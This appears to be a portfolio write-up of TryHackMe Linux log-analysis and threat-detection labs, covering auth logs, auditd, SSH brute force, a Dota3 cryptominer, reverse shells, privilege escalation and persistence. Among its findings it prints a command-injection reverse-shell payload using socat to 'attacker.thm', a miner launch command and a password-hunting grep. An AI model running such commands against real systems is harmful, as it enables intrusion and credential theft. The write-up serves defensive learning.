



# Linux Logging and Threat Detection

## Table of Contents

1. [Project Overview](#project-overview)
2. [Linux System Logging](#linux-system-logging)
3. [Linux Authentication Log Analysis](#linux-authentication-log-analysis)
4. [Package Manager Log Analysis](#package-manager-log-analysis)
5. [Auditd Investigation](#auditd-investigation)
6. [SSH Threat Detection](#ssh-threat-detection)
7. [SSH Brute-Force Attack Investigation](#ssh-brute-force-attack-investigation)
8. [Linux Public-Facing Service Investigation](#linux-public-facing-service-investigation)
9. [Process Tree Analysis](#process-tree-analysis)
10. [Linux Discovery and Enumeration](#linux-discovery-and-enumeration)
11. [Hack-and-Forget Attack Investigation](#hack-and-forget-attack-investigation)
12. [Dota3 Malware and Cryptominer Investigation](#dota3-malware-and-cryptominer-investigation)
13. [Reverse Shell Investigation](#reverse-shell-investigation)
14. [Privilege Escalation Investigation](#privilege-escalation-investigation)
15. [Linux Persistence Investigation](#linux-persistence-investigation)
16. [Tools & Technologies Used](#tools--technologies-used)
17. [Conclusion](#conclusion)

---

## 1. Project Overview

This project documents practical Linux logging, monitoring, and threat detection exercises completed using the TryHackMe virtual machine and provided log files.

The investigations focused on analysing Linux system logs, authentication records, Auditd events, SSH activity, web server logs, process execution, reverse shells, privilege escalation, and persistence mechanisms.

The objective was to identify suspicious activities, trace attacker behaviour, investigate potential security incidents, and understand how threat actors establish and maintain access to compromised Linux systems.

## 2. Linux System Logging

Linux distributions such as Debian, Ubuntu, CentOS, and RHEL store system events in plain-text log files, primarily within the `/var/log/` directory.

The investigation involved examining system messages and filtering log records using commands such as `cat`, `head`, and `grep`.

**Log Source:**

- `/var/log/syslog`

**Investigation Findings:**

- Identified `ntp.ubuntu.com` as the time server domain contacted by the VM.
- Retrieved the Yama kernel message recorded in the syslog: `becoming mindfull`.
- Examined Bash history as another source of command-line activity.

## 3. Linux Authentication Log Analysis

Linux authentication logs provide visibility into login attempts, SSH authentication, user account management, session activities, and administrative commands.

**Log Sources:**

- `/var/log/auth.log`
- `/var/log/secure`

**Investigation Areas:**

- Successful and failed login attempts.
- SSH authentication activity.
- User account creation and modification.
- Sudo command execution.
- User session activities.

**Investigation Findings:**

- Identified `10.14.94.82` as the IP address responsible for multiple failed SSH login attempts against different users.
- Identified `xerxes` as the user account created and added to the `sudo` group.
- Examined authentication records to identify user access and administrative activities.

## 4. Package Manager Log Analysis

Package manager logs record software installation and modification activities on Linux systems.

**Log Source:**

- `/var/log/dpkg.log`

**Investigation Finding:**

- Identified `6.0-28ubuntu4.1` as the installed version of the `unzip` package.

## 5. Auditd Investigation

Auditd is a Linux auditing framework used to monitor and record selected system activities, including file access and process execution.

The investigation used `ausearch` to search and interpret Auditd records based on configured audit rules.

**Investigation Findings:**

- First recorded access to `secret.thm`: `08/13/25 18:36:54`
- Original file downloaded from GitHub using Wget: `naabu_2.3.5_linux_amd64.zip`
- Network range scanned using the downloaded tool: `192.168.50.0/24`

## 6. SSH Threat Detection

SSH provides remote access to Linux systems and can become an initial access point when authentication is poorly secured.

The investigation involved examining authentication logs to identify successful SSH logins and determine the authentication method used.

**Investigation Findings:**

- First recorded SSH login by the `ubuntu` user: `2024-10-22`
- Authentication method: SSH key-based authentication.

## 7. SSH Brute-Force Attack Investigation

Investigated SSH authentication records to identify brute-force activity, targeted user accounts, and successful unauthorised access.

**Investigation Findings:**

- Date of the identified SSH brute-force activity: `2025-08-21`
- User accounts targeted by the botnet:
  - `root`
  - `roy`
  - `sol`
  - `user`
- IP address that successfully breached the root account: `91.224.92.79`

## 8. Linux Public-Facing Service Investigation

Public-facing Linux services, including web servers and applications, can be targeted by attackers attempting to exploit vulnerabilities or access sensitive information.

The investigation involved analysing the TryPingMe application and Nginx access logs to examine suspicious requests.

**Log Source:**

- `/var/log/nginx/access.log`

**Investigation Areas:**

- Analysing web server access records.
- Identifying suspicious requests made against the application.
- Investigating attempts to access server-side Python files.
- Examining the contents of the accessed file for the challenge flag.

## 9. Process Tree Analysis

Process tree analysis helps security analysts understand how processes are created and identify relationships between suspicious commands and their parent processes.

The investigation used Auditd records and process identifiers (PID and PPID) to trace suspicious activity associated with the TryPingMe application.

**Investigation Findings:**

- Suspicious command: `whoami`
- Parent Process ID (PPID): `1018`
- TryPingMe application Process ID (PID): `577`

## 10. Linux Discovery and Enumeration

Following initial access, threat actors may execute discovery commands to understand the compromised system, identify security tools, and gather information about the environment.

The investigation examined process execution records and commands used during system discovery.

**Investigation Findings:**

- Used `systemd-detect-virt` to investigate the virtualisation environment.
- Identified the antimalware binary at `/var/lib/ultrasec/malscan`.
- Identified `/home/itsupport/debug.sh` as the script that initiated the `hostname` command.
- Identified the last discovery command launched by the script:

```bash
ps -eo pid,ppid,cmd,%mem,%cpu --sort=-%cpu
```

- Identified the script author's email address as `greg@tryhackme.thm`.

## 11. Hack-and-Forget Attack Investigation

Hack-and-forget attacks involve compromising a system and using its resources for activities such as cryptocurrency mining, botnet operations, or proxy services.

The investigation focused on identifying ingress tool transfer activities through Linux Auditd process records.

**Investigation Findings:**

- Identified `artifacts.elastic.co` as the domain from which the Elastic agent was downloaded.
- Identified the downloaded helper script at `/var/tmp/helper.sh`.

## 12. Dota3 Malware and Cryptominer Investigation

Dota3 is a botnet malware associated with attacks against Linux systems using weak SSH credentials.

The investigation examined authentication and Auditd records to identify successful SSH access, attacker discovery activities, malicious file transfers, and cryptominer execution.

**Investigation Findings:**

- IP address that successfully brute-forced the exposed SSH service: `45.9.148.125`
- Command used to list previously logged-in users: `last`
- EDR processes searched for by the attacker:
  - `ds_agent`
  - `falcon`
  - `sentinel`
- Malicious archive transferred via SCP: `kernupd.tar.gz`
- Cryptominer launch command:

```bash
nohup /tmp/.apt/kernupd/kernupd
```

- Internal network range scanned for exposed SSH services: `10.10.12.1-10.10.12.10`

## 13. Reverse Shell Investigation

A reverse shell allows an attacker to establish a command-line session from a compromised system back to an external host.

The investigation used the TryPingMe application and Auditd records to examine command injection and reverse-shell activity.

**Investigation Findings:**

- Executed a command injection test using `whoami` through the TryPingMe application.
- Identified the application execution account as `svctrypingme`.
- Demonstrated reverse-shell execution using `socat`.
- Identified the reverse-shell command:

```bash
127.0.0.1 && socat TCP:attacker.thm:1337 EXEC:sh
```

- Identified `10.14.105.255` as the IP address associated with the similar reverse-shell activity recorded in the scenario Auditd logs.

## 14. Privilege Escalation Investigation

After gaining initial access, attackers may attempt to escalate privileges to obtain access to sensitive files, administrative functions, and the root account.

The investigation examined Auditd records from the TryPingMe scenario to trace commands associated with privilege escalation.

**Investigation Findings:**

- Identified the command used to search for the `pass` keyword in files:

```bash
grep -iR pass
```

- Identified `su root` as the command used to escalate privileges.
- Identified `.env.local` as the file accessed during the investigation to retrieve the root credential.

## 15. Linux Persistence Investigation

Threat actors may establish persistence to maintain access to compromised Linux systems, even after reboots or the removal of their initial access method.

The practical exercises investigated systemd services, cron jobs, backdoor user accounts, and SSH authorised keys.

**Investigation Findings:**

- **Systemd persistence:** Identified `/etc/systemd/system/tux.service` as the malicious service file and `/var/lib/misc/tux` as its executable.
- **Cron persistence:** Identified `/var/spool/cron/crontabs/root` as the modified root crontab and `/usr/sbin/phoenix` as the referenced executable.
- **Account persistence:** Identified `koichi` as the user account created and added to the `sudo` group.
- **SSH key persistence:** Identified `/root/.ssh/authorized_keys` as the file modified to allow SSH key-based persistence.

## 16. Tools & Technologies Used

- **Linux:** System navigation and log investigation.
- **Bash:** Command-line operations and system analysis.
- **Grep:** Filtering and searching log records.
- **Syslog:** Analysing Linux system events.
- **Authentication Logs:** Investigating SSH logins and user management activities.
- **Auditd:** Monitoring and investigating system activities.
- **Ausearch:** Searching and interpreting Auditd records.
- **Nginx Access Logs:** Investigating web server requests.
- **SSH:** Examining remote authentication and access activity.
- **Socat:** Understanding and investigating reverse-shell activity.
- **Systemd and Cron:** Investigating Linux persistence mechanisms.
- **TryHackMe:** Practical Linux logging and threat detection lab environment.

## 17. Conclusion

This project provided practical experience in Linux log analysis, system monitoring, and threat detection through hands-on investigation scenarios.

**By examining system logs, authentication records, Auditd events, SSH activity, web server logs, process execution, reverse shells, privilege escalation, and persistence mechanisms, I developed a better understanding of how attackers gain access, execute commands, escalate privileges, and maintain access to compromised Linux systems**


